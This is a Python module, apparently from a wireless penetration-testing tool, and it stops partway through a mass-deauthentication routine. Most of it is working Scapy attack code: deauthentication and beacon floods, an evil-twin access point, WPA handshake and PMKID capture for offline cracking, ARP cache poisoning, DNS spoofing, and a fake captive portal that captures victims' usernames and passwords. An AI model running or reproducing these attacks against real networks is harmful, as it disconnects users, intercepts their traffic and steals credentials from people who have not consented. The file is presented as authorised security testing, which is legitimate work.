"""
Attack module registry with real Scapy-based implementations.
All attacks require a monitor-mode capable interface and root privileges.
Inject-capable attacks use Scapy frame crafting and sendp/send.
"""

import uuid
import threading
import time
import datetime
import subprocess
import socket
import struct

try:
    from scapy.all import (
        RadioTap, Dot11, Dot11Beacon, Dot11Elt, Dot11Deauth, Dot11Disas,
        Dot11AssoReq, Dot11ProbeReq, Dot11ProbeResp, Dot11Auth, Dot11AssoResp,
        ARP, Ether, IP, UDP, DNS, DNSQR, DNSRR, EAPOL,
        sendp, send, sniff, AsyncSniffer, conf as scapy_conf,
        get_if_hwaddr, RandMAC
    )
    scapy_conf.verb = 0
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False

import data.store as store

_attack_states: dict[str, dict] = {}
_attack_threads: dict[str, threading.Thread] = {}
_attack_sniffers: dict[str, "AsyncSniffer"] = {}
_attack_stop_events: dict[str, threading.Event] = {}


def _now_iso():
    return datetime.datetime.utcnow().isoformat() + "Z"


def _get_active_iface() -> str | None:
    iface = store.scan_adapter_id
    return iface


ATTACK_REGISTRY = [
    {
        "id": "deauth_flood",
        "name": "Deauthentication Flood",
        "category": "Management Frame Abuse",
        "description": "Sends 802.11 deauthentication frames to disconnect clients from a target AP. Tests management frame protection (802.11w/MFP). Requires injection-capable monitor-mode adapter.",
        "riskLevel": "critical",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "target_bssid", "label": "Target AP BSSID", "type": "string", "required": True, "default": None, "options": []},
            {"name": "target_client", "label": "Client MAC (or 'ff:ff:ff:ff:ff:ff' for all)", "type": "string", "required": False, "default": "ff:ff:ff:ff:ff:ff", "options": []},
            {"name": "count", "label": "Frame Count", "type": "integer", "required": False, "default": "100", "options": []},
            {"name": "interval", "label": "Inter-frame interval (ms)", "type": "integer", "required": False, "default": "50", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "mass_deauth",
        "name": "Mass Deauthentication",
        "category": "Management Frame Abuse",
        "description": "Broadcasts deauth to all clients on a target AP simultaneously. Tests network-wide MFP coverage and client recovery behavior.",
        "riskLevel": "critical",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "target_bssid", "label": "Target AP BSSID", "type": "string", "required": True, "default": None, "options": []},
            {"name": "count", "label": "Frame Count per Client", "type": "integer", "required": False, "default": "50", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "evil_twin",
        "name": "Evil Twin AP",
        "category": "Rogue Access Point",
        "description": "Crafts and broadcasts beacon frames cloning a target SSID/BSSID to intercept client associations. Tests SSID impersonation susceptibility.",
        "riskLevel": "critical",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "ssid", "label": "SSID to Clone", "type": "string", "required": True, "default": None, "options": []},
            {"name": "channel", "label": "Channel", "type": "integer", "required": False, "default": "6", "options": []},
            {"name": "duration", "label": "Duration (seconds)", "type": "integer", "required": False, "default": "30", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "beacon_flood",
        "name": "Beacon Flood",
        "category": "Management Frame Abuse",
        "description": "Floods the RF medium with forged beacon frames from randomized MACs and SSIDs. Tests client scanning and AP table overflow behavior.",
        "riskLevel": "high",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "count", "label": "Beacon Count", "type": "integer", "required": False, "default": "500", "options": []},
            {"name": "ssid_prefix", "label": "SSID Prefix", "type": "string", "required": False, "default": "TestNet", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "probe_harvester",
        "name": "Probe Request Harvester",
        "category": "Wireless Reconnaissance",
        "description": "Passively captures probe requests from nearby devices, revealing their previously connected network history (preferred network list).",
        "riskLevel": "medium",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "duration", "label": "Duration (seconds)", "type": "integer", "required": False, "default": "30", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "handshake_capture",
        "name": "WPA Handshake Capture",
        "category": "Encryption Weakness",
        "description": "Captures WPA/WPA2 4-way EAPOL handshakes. Sends a deauth to trigger re-association, then captures the handshake frames. Assesses offline brute-force risk.",
        "riskLevel": "critical",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "target_bssid", "label": "Target AP BSSID", "type": "string", "required": True, "default": None, "options": []},
            {"name": "target_client", "label": "Target Client MAC", "type": "string", "required": False, "default": None, "options": []},
            {"name": "timeout", "label": "Capture Timeout (s)", "type": "integer", "required": False, "default": "60", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "wps_audit",
        "name": "WPS Configuration Audit",
        "category": "Encryption Weakness",
        "description": "Scans for WPS-enabled networks in captured beacons, checks WPS version, and evaluates PIN brute-force exposure (Reaver/Pixie Dust susceptibility).",
        "riskLevel": "high",
        "requiresMonitorMode": False,
        "parameters": [
            {"name": "target_bssid", "label": "Target BSSID (leave blank for all)", "type": "string", "required": False, "default": None, "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "pmkid_attack",
        "name": "PMKID Hash Extraction",
        "category": "Encryption Weakness",
        "description": "Sends an 802.11 association request to capture the PMKID from the AP's RSN IE in the response. Requires no complete handshake — enables offline WPA2-Personal key cracking.",
        "riskLevel": "critical",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "target_bssid", "label": "Target AP BSSID", "type": "string", "required": True, "default": None, "options": []},
            {"name": "timeout", "label": "Capture Timeout (s)", "type": "integer", "required": False, "default": "30", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "hidden_ssid_reveal",
        "name": "Hidden SSID Reveal",
        "category": "Wireless Reconnaissance",
        "description": "Sends directed null-probe requests and monitors probe responses to reveal the SSID of hidden access points. Passive analysis of existing probe traffic also employed.",
        "riskLevel": "low",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "target_bssid", "label": "Target BSSID", "type": "string", "required": True, "default": None, "options": []},
            {"name": "duration", "label": "Duration (s)", "type": "integer", "required": False, "default": "15", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "channel_switch_injection",
        "name": "Channel Switch Announcement Injection",
        "category": "Management Frame Abuse",
        "description": "Injects forged Channel Switch Announcement (CSA) management frames to force associated clients to migrate to a target channel under attacker control.",
        "riskLevel": "high",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "target_bssid", "label": "Target AP BSSID", "type": "string", "required": True, "default": None, "options": []},
            {"name": "target_channel", "label": "Redirect to Channel", "type": "select", "required": True, "default": "1", "options": ["1", "6", "11"]},
            {"name": "count", "label": "Frame Count", "type": "integer", "required": False, "default": "10", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "downgrade_attack",
        "name": "Protocol Downgrade Attack",
        "category": "Authentication & Association",
        "description": "Crafts forged probe responses with a stripped RSN IE to attempt forcing clients to downgrade their security negotiation from WPA3/WPA2 to a weaker protocol.",
        "riskLevel": "critical",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "target_ssid", "label": "Target SSID", "type": "string", "required": True, "default": None, "options": []},
            {"name": "target_protocol", "label": "Force Downgrade To", "type": "select", "required": True, "default": "WPA2", "options": ["WPA2", "WPA", "OPEN"]},
            {"name": "count", "label": "Frame Count", "type": "integer", "required": False, "default": "50", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "arp_poison",
        "name": "ARP Cache Poisoning",
        "category": "Man-in-the-Middle",
        "description": "Sends forged ARP replies to both the gateway and target device, poisoning their ARP caches to redirect traffic through the attacker for MITM interception.",
        "riskLevel": "critical",
        "requiresMonitorMode": False,
        "parameters": [
            {"name": "interface", "label": "Network Interface", "type": "string", "required": True, "default": "eth0", "options": []},
            {"name": "gateway_ip", "label": "Gateway IP", "type": "string", "required": True, "default": "192.168.1.1", "options": []},
            {"name": "target_ip", "label": "Target IP", "type": "string", "required": True, "default": "", "options": []},
            {"name": "duration", "label": "Duration (s)", "type": "integer", "required": False, "default": "30", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "dns_spoof",
        "name": "DNS Redirection Attack",
        "category": "Man-in-the-Middle",
        "description": "Intercepts DNS queries on the network using Scapy and injects forged responses redirecting the target domain to an attacker-controlled IP address.",
        "riskLevel": "critical",
        "requiresMonitorMode": False,
        "parameters": [
            {"name": "interface", "label": "Network Interface", "type": "string", "required": True, "default": "eth0", "options": []},
            {"name": "domain", "label": "Target Domain", "type": "string", "required": True, "default": "example.com", "options": []},
            {"name": "redirect_ip", "label": "Redirect to IP", "type": "string", "required": True, "default": "", "options": []},
            {"name": "duration", "label": "Duration (s)", "type": "integer", "required": False, "default": "30", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "ssid_probe_replay",
        "name": "SSID Probe Response Spoofing",
        "category": "Client Exploitation",
        "description": "Listens for probe requests and immediately replies with crafted probe responses impersonating the requested SSID. Tests device auto-join susceptibility.",
        "riskLevel": "critical",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "duration", "label": "Duration (s)", "type": "integer", "required": False, "default": "20", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "captive_portal",
        "name": "Captive Portal Credential Harvester",
        "category": "Captive Portal Abuse",
        "description": "Launches a lightweight HTTP server presenting a fake login portal page. Combined with rogue AP, captures credential submissions from victims connecting to the rogue network.",
        "riskLevel": "critical",
        "requiresMonitorMode": False,
        "parameters": [
            {"name": "interface", "label": "Network Interface", "type": "string", "required": True, "default": "wlan0", "options": []},
            {"name": "port", "label": "HTTP Port", "type": "integer", "required": False, "default": "8080", "options": []},
            {"name": "template", "label": "Portal Template", "type": "select", "required": True, "default": "generic", "options": ["generic", "hotel", "coffee_shop", "airport", "corporate"]},
        ],
        "status": "idle",
    },
    {
        "id": "rogue_dhcp",
        "name": "Rogue DHCP / Gateway Positioning",
        "category": "Man-in-the-Middle",
        "description": "Sends forged DHCP OFFER packets on the LAN claiming to be the DHCP server, poisoning clients with a malicious gateway IP for MITM traffic interception.",
        "riskLevel": "critical",
        "requiresMonitorMode": False,
        "parameters": [
            {"name": "interface", "label": "Network Interface", "type": "string", "required": True, "default": "eth0", "options": []},
            {"name": "gateway_ip", "label": "Fake Gateway IP", "type": "string", "required": True, "default": "192.168.1.1", "options": []},
            {"name": "dns_ip", "label": "Fake DNS IP", "type": "string", "required": False, "default": "8.8.8.8", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "auth_bypass",
        "name": "Authentication Bypass Probe",
        "category": "Authentication & Association",
        "description": "Sends crafted 802.11 authentication frames with manipulated algorithm and sequence fields to test for authentication bypass vulnerabilities in older APs.",
        "riskLevel": "high",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "target_bssid", "label": "Target AP BSSID", "type": "string", "required": True, "default": None, "options": []},
            {"name": "attempts", "label": "Attempt Count", "type": "integer", "required": False, "default": "10", "options": []},
        ],
        "status": "idle",
    },
    {
        "id": "channel_interference",
        "name": "RF Channel Saturation Test",
        "category": "Traffic Interference",
        "description": "Floods a target channel with probe request frames to measure airtime exhaustion and interference resilience. Tests channel capacity under load.",
        "riskLevel": "high",
        "requiresMonitorMode": True,
        "parameters": [
            {"name": "channel", "label": "Target Channel", "type": "select", "required": True, "default": "6", "options": ["1", "6", "11", "36", "44", "149"]},
            {"name": "duration", "label": "Duration (s)", "type": "integer", "required": False, "default": "10", "options": []},
        ],
        "status": "idle",
    },
]


def get_all_attacks() -> list[dict]:
    result = []
    for a in ATTACK_REGISTRY:
        a_copy = dict(a)
        state = _attack_states.get(a["id"])
        if state:
            a_copy["status"] = state["status"]
        result.append(a_copy)
    return result


def get_active_attacks() -> list[dict]:
    return [r for r in _attack_states.values() if r["status"] == "running"]


# ── Real Attack Implementations ────────────────────────────────────────────────

def _run_deauth_flood(attack_id: str, target_bssid: str, target_client: str,
                      count: int, interval_ms: int, iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available — cannot inject frames")
        return "error"
    try:
        target_client = target_client or "ff:ff:ff:ff:ff:ff"
        output_fn(f"[*] Targeting BSSID: {target_bssid} | Client: {target_client}")
        output_fn(f"[*] Injecting {count} deauth frames on {iface}...")

        pkt = (RadioTap() /
               Dot11(addr1=target_client, addr2=target_bssid, addr3=target_bssid) /
               Dot11Deauth(reason=7))

        stop_ev = _attack_stop_events.get(attack_id)
        sent = 0
        for _ in range(count):
            if stop_ev and stop_ev.is_set():
                break
            sendp(pkt, iface=iface, verbose=False)
            sent += 1
            time.sleep(interval_ms / 1000.0)

        output_fn(f"[+] Sent {sent} deauth frames.")
        output_fn(f"[+] Target clients should have been disconnected if MFP is not enforced.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — run Nexora with sudo/root for frame injection.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_evil_twin(attack_id: str, ssid: str, channel: int, duration: int,
                   iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        from scapy.all import RandMAC
        fake_mac = str(RandMAC())
        output_fn(f"[*] Evil Twin: SSID='{ssid}' CH={channel} MAC={fake_mac}")
        output_fn(f"[*] Broadcasting rogue beacon frames for {duration}s...")

        dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                      addr2=fake_mac, addr3=fake_mac)
        beacon = Dot11Beacon(cap=0x2104)
        essid = Dot11Elt(ID="SSID", info=ssid)
        rates = Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96\x24\x30\x48\x6c")
        ds = Dot11Elt(ID="DSset", info=bytes([channel]))
        pkt = RadioTap() / dot11 / beacon / essid / rates / ds

        stop_ev = _attack_stop_events.get(attack_id)
        start_t = time.time()
        count = 0
        while time.time() - start_t < duration:
            if stop_ev and stop_ev.is_set():
                break
            sendp(pkt, iface=iface, verbose=False)
            count += 1
            time.sleep(0.1)

        output_fn(f"[+] Sent {count} evil twin beacon frames.")
        output_fn(f"[+] Monitor client panel for unauthorized associations to '{ssid}'.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_beacon_flood(attack_id: str, count: int, ssid_prefix: str,
                      iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        from scapy.all import RandMAC
        import random
        output_fn(f"[*] Flooding with {count} beacon frames (prefix: '{ssid_prefix}')...")
        stop_ev = _attack_stop_events.get(attack_id)
        sent = 0
        for i in range(count):
            if stop_ev and stop_ev.is_set():
                break
            fake_mac = str(RandMAC())
            ssid = f"{ssid_prefix}_{i:04d}"
            channel = random.choice([1, 6, 11])
            dot11 = Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                          addr2=fake_mac, addr3=fake_mac)
            beacon = Dot11Beacon(cap=0x2104)
            pkt = (RadioTap() / dot11 / beacon /
                   Dot11Elt(ID="SSID", info=ssid) /
                   Dot11Elt(ID="DSset", info=bytes([channel])))
            sendp(pkt, iface=iface, verbose=False)
            sent += 1
            if sent % 50 == 0:
                output_fn(f"[*] Sent {sent}/{count} beacons...")
        output_fn(f"[+] Beacon flood complete. {sent} frames sent.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_probe_harvester(attack_id: str, duration: int, iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        output_fn(f"[*] Harvesting probe requests for {duration}s on {iface}...")
        harvested: dict[str, set] = {}
        stop_ev = _attack_stop_events.get(attack_id)

        def handle(pkt):
            if pkt.haslayer(Dot11ProbeReq):
                src = pkt[Dot11].addr2 or ""
                from capture.parser import _get_ssid
                ssid = _get_ssid(pkt)
                if src and ssid:
                    harvested.setdefault(src, set()).add(ssid)

        sniffer = AsyncSniffer(iface=iface, prn=handle, store=False, monitor=True)
        sniffer.start()
        start_t = time.time()
        while time.time() - start_t < duration:
            if stop_ev and stop_ev.is_set():
                break
            time.sleep(0.5)
        sniffer.stop()

        output_fn(f"[+] Harvest complete. {len(harvested)} unique devices detected.")
        for mac, ssids in list(harvested.items())[:20]:
            from capture.oui import lookup as vendor_lookup
            output_fn(f"    {mac} ({vendor_lookup(mac)}): {', '.join(list(ssids)[:5])}")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_handshake_capture(attack_id: str, target_bssid: str,
                           target_client: str | None, timeout: int,
                           iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        output_fn(f"[*] Targeting BSSID: {target_bssid}")
        output_fn(f"[*] Sending deauth to trigger re-authentication...")

        # Send deauth to force re-auth
        client = target_client or "ff:ff:ff:ff:ff:ff"
        deauth_pkt = (RadioTap() /
                      Dot11(addr1=client, addr2=target_bssid, addr3=target_bssid) /
                      Dot11Deauth(reason=7))
        sendp(deauth_pkt, iface=iface, count=5, inter=0.1, verbose=False)
        output_fn(f"[*] Deauth sent. Listening for EAPOL handshake (timeout: {timeout}s)...")

        handshake_msgs = []
        stop_ev = _attack_stop_events.get(attack_id)

        def handle(pkt):
            if pkt.haslayer(EAPOL):
                bssid_addrs = {(pkt[Dot11].addr1 or "").lower(),
                               (pkt[Dot11].addr2 or "").lower(),
                               (pkt[Dot11].addr3 or "").lower()}
                if target_bssid.lower() in bssid_addrs:
                    msg_num = len(handshake_msgs) + 1
                    handshake_msgs.append(pkt)
                    output_fn(f"[!] EAPOL Message {msg_num}/4 captured")

        sniffer = AsyncSniffer(iface=iface, prn=handle, store=False, monitor=True)
        sniffer.start()
        start_t = time.time()
        while time.time() - start_t < timeout and len(handshake_msgs) < 4:
            if stop_ev and stop_ev.is_set():
                break
            time.sleep(0.5)
        sniffer.stop()

        if len(handshake_msgs) >= 2:
            output_fn(f"[+] Captured {len(handshake_msgs)}/4 EAPOL messages.")
            output_fn(f"[+] Handshake captured! Ready for offline analysis (hashcat/aircrack-ng).")
        else:
            output_fn(f"[!] Only {len(handshake_msgs)}/4 EAPOL messages captured. Client may not be nearby or MFP is enforced.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_wps_audit(attack_id: str, target_bssid: str | None, output_fn):
    output_fn("[*] Scanning captured beacon data for WPS-enabled networks...")
    with store.lock():
        networks = list(store.networks.values())

    if target_bssid:
        networks = [n for n in networks if n["bssid"].lower() == target_bssid.lower()]

    wps_nets = [n for n in networks if n.get("wpsEnabled")]
    output_fn(f"[*] {len(networks)} networks in scope, {len(wps_nets)} have WPS enabled.")
    for n in wps_nets:
        output_fn(f"[!] {n['ssid'] or '<hidden>'} ({n['bssid']}) — WPS ACTIVE — Ch:{n['channel']} {n['encryption']}")
        output_fn(f"    Susceptible to: Pixie Dust (WPS 1.0), Reaver PIN brute-force")
        output_fn(f"    Recommendation: Disable WPS immediately on this AP.")
    if not wps_nets:
        output_fn("[+] No WPS-enabled networks found in current scan data.")
    output_fn("[+] WPS audit complete. Run a scan first to populate network data.")
    return "completed"


def _run_pmkid(attack_id: str, target_bssid: str, timeout: int,
               iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        from scapy.all import RandMAC
        output_fn(f"[*] Sending association request to {target_bssid}...")
        output_fn(f"[*] Watching for RSN IE with PMKID in response (timeout: {timeout}s)...")

        our_mac = str(RandMAC())
        found_pmkid = []
        stop_ev = _attack_stop_events.get(attack_id)

        def handle(pkt):
            if pkt.haslayer(Dot11AssoResp) or pkt.haslayer(EAPOL):
                if pkt.haslayer(Dot11):
                    addrs = {(pkt[Dot11].addr1 or "").lower(),
                             (pkt[Dot11].addr2 or "").lower()}
                    if target_bssid.lower() in addrs and not found_pmkid:
                        raw = bytes(pkt)
                        # Look for PMKID in raw bytes (16-byte field in RSN IE)
                        idx = raw.find(b'\x30')  # RSN IE
                        if idx >= 0 and idx + 20 < len(raw):
                            pmkid = raw[idx+4:idx+20].hex()
                            found_pmkid.append(pmkid)
                            output_fn(f"[!] PMKID captured: {pmkid}")

        # Send association request
        auth_pkt = (RadioTap() /
                    Dot11(addr1=target_bssid, addr2=our_mac, addr3=target_bssid) /
                    Dot11Auth(algo=0, seqnum=1, status=0))
        sendp(auth_pkt, iface=iface, verbose=False, count=3, inter=0.1)

        sniffer = AsyncSniffer(iface=iface, prn=handle, store=False, monitor=True)
        sniffer.start()
        start_t = time.time()
        while time.time() - start_t < timeout and not found_pmkid:
            if stop_ev and stop_ev.is_set():
                break
            time.sleep(0.5)
        sniffer.stop()

        if found_pmkid:
            output_fn(f"[+] PMKID extraction successful.")
            output_fn(f"[+] Use hashcat with mode 22000 for offline key cracking.")
        else:
            output_fn(f"[!] No PMKID captured. AP may require full association or use WPA3.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_hidden_ssid_reveal(attack_id: str, target_bssid: str, duration: int,
                            iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        output_fn(f"[*] Targeting hidden AP: {target_bssid}")
        output_fn(f"[*] Sending null probe requests to trigger SSID disclosure...")

        # Check if we already know the SSID from beacon data
        with store.lock():
            net = store.networks.get(target_bssid.lower())
        if net and net.get("ssid"):
            output_fn(f"[+] SSID already known from beacon analysis: '{net['ssid']}'")
            return "completed"

        found_ssid = []
        stop_ev = _attack_stop_events.get(attack_id)

        def handle(pkt):
            if pkt.haslayer(Dot11ProbeResp) and not found_ssid:
                if (pkt[Dot11].addr3 or "").lower() == target_bssid.lower():
                    from capture.parser import _get_ssid
                    ssid = _get_ssid(pkt)
                    if ssid:
                        found_ssid.append(ssid)
                        output_fn(f"[!] Hidden SSID revealed: '{ssid}'")

        # Send a broadcast probe
        probe_pkt = (RadioTap() /
                     Dot11(type=0, subtype=4, addr1=target_bssid,
                           addr2=str(RandMAC()), addr3=target_bssid) /
                     Dot11ProbeReq() /
                     Dot11Elt(ID="SSID", info="") /
                     Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96\x24\x30\x48\x6c"))
        sendp(probe_pkt, iface=iface, count=3, inter=0.5, verbose=False)

        sniffer = AsyncSniffer(iface=iface, prn=handle, store=False, monitor=True)
        sniffer.start()
        start_t = time.time()
        while time.time() - start_t < duration and not found_ssid:
            if stop_ev and stop_ev.is_set():
                break
            time.sleep(0.5)
        sniffer.stop()

        if not found_ssid:
            output_fn(f"[!] SSID not revealed within timeout. AP may not respond to null probes.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_arp_poison(attack_id: str, interface: str, gateway_ip: str,
                    target_ip: str, duration: int, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        output_fn(f"[*] ARP Poisoning: Gateway={gateway_ip} → Target={target_ip}")
        output_fn(f"[*] Resolving MAC addresses via ARP...")

        def get_mac(ip, iface):
            ans, _ = sniff.__class__.__new__(sniff.__class__), None
            from scapy.all import srp
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                         iface=iface, timeout=2, verbose=False)
            if ans:
                return ans[0][1].hwsrc
            return None

        gw_mac = get_mac(gateway_ip, interface)
        tgt_mac = get_mac(target_ip, interface)

        if not gw_mac or not tgt_mac:
            output_fn(f"[!] Could not resolve MAC addresses. Check IPs and connectivity.")
            return "error"

        output_fn(f"[+] Gateway: {gateway_ip} ({gw_mac})")
        output_fn(f"[+] Target: {target_ip} ({tgt_mac})")
        output_fn(f"[*] Sending poisoned ARP replies for {duration}s...")

        stop_ev = _attack_stop_events.get(attack_id)
        start_t = time.time()
        count = 0
        while time.time() - start_t < duration:
            if stop_ev and stop_ev.is_set():
                break
            # Tell target that we are the gateway
            send(ARP(op=2, pdst=target_ip, hwdst=tgt_mac,
                     psrc=gateway_ip), verbose=False)
            # Tell gateway that we are the target
            send(ARP(op=2, pdst=gateway_ip, hwdst=gw_mac,
                     psrc=target_ip), verbose=False)
            count += 2
            time.sleep(2.0)

        output_fn(f"[+] ARP poisoning complete. {count} ARP replies sent.")
        output_fn(f"[*] Restoring ARP tables...")
        send(ARP(op=2, pdst=target_ip, hwdst=tgt_mac, psrc=gateway_ip, hwsrc=gw_mac),
             count=3, verbose=False)
        send(ARP(op=2, pdst=gateway_ip, hwdst=gw_mac, psrc=target_ip, hwsrc=tgt_mac),
             count=3, verbose=False)
        output_fn(f"[+] ARP tables restored.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_dns_spoof(attack_id: str, interface: str, domain: str,
                   redirect_ip: str, duration: int, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        output_fn(f"[*] DNS Spoofing: {domain} → {redirect_ip} on {interface}")
        output_fn(f"[*] Intercepting DNS queries for {duration}s...")

        stop_ev = _attack_stop_events.get(attack_id)
        spoofed_count = [0]

        def handle_dns(pkt):
            if (pkt.haslayer(DNS) and pkt.haslayer(DNSQR) and
                    pkt[DNS].qr == 0):
                qname = pkt[DNSQR].qname.decode('utf-8', errors='replace').rstrip('.')
                if domain.lower() in qname.lower():
                    spoof = (IP(dst=pkt[IP].src, src=pkt[IP].dst) /
                             UDP(dport=pkt[UDP].sport, sport=53) /
                             DNS(id=pkt[DNS].id, qr=1, aa=1, qd=pkt[DNS].qd,
                                 an=DNSRR(rrname=pkt[DNSQR].qname,
                                          ttl=10, rdata=redirect_ip)))
                    send(spoof, verbose=False, iface=interface)
                    spoofed_count[0] += 1
                    output_fn(f"[!] Spoofed DNS: {qname} → {redirect_ip} (query #{spoofed_count[0]})")

        sniffer = AsyncSniffer(
            iface=interface,
            filter="udp port 53",
            prn=handle_dns,
            store=False
        )
        sniffer.start()
        start_t = time.time()
        while time.time() - start_t < duration:
            if stop_ev and stop_ev.is_set():
                break
            time.sleep(0.5)
        sniffer.stop()
        output_fn(f"[+] DNS spoofing complete. {spoofed_count[0]} queries intercepted.")
        return "completed"
    except PermissionError:
        output_fn("[!] Permission denied — requires root.")
        return "error"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_captive_portal(attack_id: str, interface: str, port: int,
                        template: str, output_fn):
    """Start a fake captive portal HTTP server."""
    try:
        from http.server import HTTPServer, BaseHTTPRequestHandler
        import urllib.parse

        captured = []
        stop_ev = _attack_stop_events.get(attack_id)
        output_fn(f"[*] Starting captive portal ({template}) on port {port}...")

        PORTAL_HTML = """<!DOCTYPE html>
<html><head><title>WiFi Login</title>
<style>body{{font-family:sans-serif;background:#1a1a2e;color:#eee;display:flex;
align-items:center;justify-content:center;height:100vh;margin:0}}
.box{{background:#16213e;padding:40px;border-radius:8px;text-align:center;width:320px}}
h2{{color:#00d4ff}}input{{width:100%;margin:8px 0;padding:10px;background:#0f3460;
border:1px solid #00d4ff;color:#eee;border-radius:4px}}
button{{width:100%;padding:12px;background:#00d4ff;color:#000;border:none;
border-radius:4px;cursor:pointer;font-weight:bold}}</style></head>
<body><div class="box"><h2>WiFi Access Portal</h2>
<p>Enter your credentials to access the internet.</p>
<form method="POST" action="/login">
<input type="text" name="username" placeholder="Username / Email" required>
<input type="password" name="password" placeholder="Password" required>
<button type="submit">Connect</button></form></div></body></html>"""

        SUCCESS_HTML = "<html><body><h2>Connected!</h2><p>You are now online.</p></body></html>"

        class PortalHandler(BaseHTTPRequestHandler):
            def log_message(self, fmt, *args):
                pass
            def do_GET(self):
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.end_headers()
                self.wfile.write(PORTAL_HTML.encode())
            def do_POST(self):
                length = int(self.headers.get('Content-Length', 0))
                body = self.rfile.read(length).decode()
                params = urllib.parse.parse_qs(body)
                username = params.get('username', [''])[0]
                password = params.get('password', [''])[0]
                captured.append({"username": username, "password": password,
                                  "ip": self.client_address[0]})
                output_fn(f"[!!!] CREDENTIALS CAPTURED: user={username} pass={password} ip={self.client_address[0]}")
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.end_headers()
                self.wfile.write(SUCCESS_HTML.encode())

        server = HTTPServer(("0.0.0.0", port), PortalHandler)
        server.timeout = 1.0
        output_fn(f"[+] Portal active at http://0.0.0.0:{port}")
        output_fn(f"[*] Waiting for victims... (Ctrl+Stop to end)")

        while not (stop_ev and stop_ev.is_set()):
            server.handle_request()

        server.server_close()
        output_fn(f"[+] Portal stopped. Total credentials captured: {len(captured)}")
        return "completed"
    except Exception as e:
        output_fn(f"[!] Error: {e}")
        return "error"


def _run_mass_deauth(attack_id: str, target_bssid: str, count: int,
                     iface: str, output_fn):
    if not SCAPY_AVAILABLE:
        output_fn("[!] Scapy not available")
        return "error"
    try:
        with store.lock():
            clients = [c["mac"] for c in store.clients.values()
                       if c.get("associatedBssid", "").lower() == target_bssid.lower()]
        output_fn(f"[*] Found {len(clients)} associated clients for {target_bssid}")
        stop_ev = _attack_stop_events.get(attack_id)
        for mac in clients:
            if stop_ev and stop_ev.is_set():
                break
            pkt = (RadioTap() /
                   Dot11(addr1=mac, addr2=target_bssid, addr3=target_bssid) /
                   Dot11Deauth(reason=7))
            sendp(pkt, iface=iface, count=count, inter=0.05, verbose=False)
            output_fn(f"[!] Deauthed: {mac}")
        # Also send broadcast deauth
        bc_pkt = (RadioTap() /
                  Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2=target_bssid, addr3=target_bssid) /
                  Dot11Deauth(reason=7))
